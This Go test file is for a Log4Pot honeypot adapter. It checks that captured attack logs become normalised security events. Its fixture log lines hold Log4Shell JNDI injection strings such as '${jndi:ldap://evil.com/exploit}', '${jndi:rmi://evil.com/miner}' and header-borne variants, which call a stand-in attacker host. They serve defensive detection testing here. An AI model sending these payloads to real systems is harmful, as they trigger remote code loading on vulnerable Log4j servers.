package log4pot

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/schema"
)

var uuidRE = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$`)

var log4potLogLines = []string{
	`{"timestamp":"2026-01-15T10:30:00Z","src_ip":"192.168.1.100","src_port":45678,"dst_port":8080,"request_path":"/api/login","method":"GET","headers":{"User-Agent":"${jndi:ldap://evil.com/a}"},"payload":"${jndi:ldap://evil.com/exploit}","deobfuscated_payload":"${jndi:ldap://evil.com/exploit}","protocol":"http"}`,
	`{"timestamp":"2026-01-15T10:30:05Z","src_ip":"10.0.0.50","src_port":12345,"dst_port":443,"request_path":"/search","method":"POST","headers":{"X-Api-Token":"${jndi:rmi://evil.com/b}"},"payload":"${jndi:rmi://evil.com/miner}","deobfuscated_payload":"${jndi:rmi://evil.com/miner}","protocol":"https"}`,
	`{"timestamp":"2026-01-15T10:30:10Z","src_ip":"172.16.0.1","src_port":9999,"dst_port":8080,"request_path":"/admin","method":"GET","headers":{"User-Agent":"Mozilla/5.0"},"payload":"${jndi:ldap://evil.com/c}","deobfuscated_payload":"${jndi:ldap://evil.com/c}","protocol":"http"}`,
}

func TestLog4PotE2E_TranslatePipeline(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "log4j-trap-01",
		DecoyTier:     4,
		SessionPrefix: "log4pot",
	}, logger)

	var events []schema.Event
	for i, line := range log4potLogLines {
		ev, err := a.translate([]byte(line))
		if err != nil {
			t.Fatalf("line %d: translate error: %v", i, err)
		}
		if ev == nil {
			t.Fatalf("line %d: expected event, got nil", i)
		}
		events = append(events, *ev)
	}

	if len(events) != len(log4potLogLines) {
		t.Fatalf("got %d events, want %d", len(events), len(log4potLogLines))
	}

	validSeverities := map[string]bool{
		"info": true, "low": true, "medium": true, "high": true, "critical": true,
	}

	for i, ev := range events {
		t.Run(log4potLogLines[i][:40], func(t *testing.T) {
			if !uuidRE.MatchString(ev.EventID) {
				t.Errorf("event %d: EventID %q is not a valid UUID", i, ev.EventID)
			}
			if ev.Timestamp.IsZero() {
				t.Errorf("event %d: Timestamp is zero", i)
			}
			if ev.Version != "1.0" {
				t.Errorf("event %d: Version = %q, want %q", i, ev.Version, "1.0")
			}
			if ev.Source.Decoy != "log4j-trap-01" {
				t.Errorf("event %d: Source.Decoy = %q, want %q", i, ev.Source.Decoy, "log4j-trap-01")
			}
			if ev.Source.Tier != 4 {
				t.Errorf("event %d: Source.Tier = %d, want %d", i, ev.Source.Tier, 4)
			}
			if !strings.HasPrefix(ev.SessionID, "log4pot-") {
				t.Errorf("event %d: SessionID %q missing prefix", i, ev.SessionID)
			}
			if ev.EventType != "command.exec" {
				t.Errorf("event %d: EventType = %q, want %q", i, ev.EventType, "command.exec")
			}
			if ev.Severity != "critical" {
				t.Errorf("event %d: Severity = %q, want %q", i, ev.Severity, "critical")
			}
			if !validSeverities[ev.Severity] {
				t.Errorf("event %d: Severity %q is not valid", i, ev.Severity)
			}
			if ev.Data == nil {
				t.Errorf("event %d: Data is nil", i)
			}
			if ev.ContentHash != "" {
				t.Errorf("event %d: ContentHash should be empty", i)
			}
			if ev.Adapter.Name != "log4pot" {
				t.Errorf("event %d: Adapter.Name = %q, want %q", i, ev.Adapter.Name, "log4pot")
			}
		})
	}

	t.Run("first_event_header_injection", func(t *testing.T) {
		ev := events[0]
		if ev.Data["injection_point"] != "User-Agent" {
			t.Errorf("injection_point = %v, want %q", ev.Data["injection_point"], "User-Agent")
		}
		if ev.Data["payload"] != "${jndi:ldap://evil.com/exploit}" {
			t.Errorf("payload = %v, unexpected", ev.Data["payload"])
		}
	})

	t.Run("timestamps_parsed_correctly", func(t *testing.T) {
		for i, ev := range events {
			if ev.Timestamp.Year() != 2026 {
				t.Errorf("event %d: Timestamp.Year = %d, want 2026", i, ev.Timestamp.Year())
			}
		}
	})
}

func TestLog4PotE2E_StartContextCancellation(t *testing.T) {
	dir := t.TempDir()
	logPath := dir + "/log4pot.json"

	f, err := os.Create(logPath)
	if err != nil {
		t.Fatalf("create temp log: %v", err)
	}
	f.Close()

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{LogPath: logPath}, adapter.Config{
		DecoyName:     "e2e-log4pot",
		DecoyTier:     2,
		SessionPrefix: "log4pot",
	}, logger)

	events := make(chan schema.Event, 100)
	ctx, cancel := context.WithCancel(context.Background())

	errCh := make(chan error, 1)
	go func() {
		errCh <- a.Start(ctx, events)
	}()

	time.Sleep(200 * time.Millisecond)
	cancel()

	select {
	case err := <-errCh:
		if err != context.Canceled {
			t.Errorf("Start() error = %v, want context.Canceled", err)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("Start() did not return after context cancellation")
	}
}

func TestLog4PotE2E_JSONRoundTrip(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "roundtrip-test",
		DecoyTier:     1,
		SessionPrefix: "log4pot",
	}, logger)

	for i, line := range log4potLogLines {
		ev, err := a.translate([]byte(line))
		if err != nil {
			t.Fatalf("line %d: translate error: %v", i, err)
		}
		if ev == nil {
			t.Fatalf("line %d: nil event", i)
		}

		data, err := ev.JSON()
		if err != nil {
			t.Fatalf("line %d: JSON() error: %v", i, err)
		}

		var restored schema.Event
		if err := json.Unmarshal(data, &restored); err != nil {
			t.Fatalf("line %d: round-trip unmarshal error: %v", i, err)
		}
		if restored.EventID != ev.EventID {
			t.Errorf("line %d: round-trip EventID mismatch", i)
		}
		if restored.EventType != ev.EventType {
			t.Errorf("line %d: round-trip EventType mismatch", i)
		}
	}
}
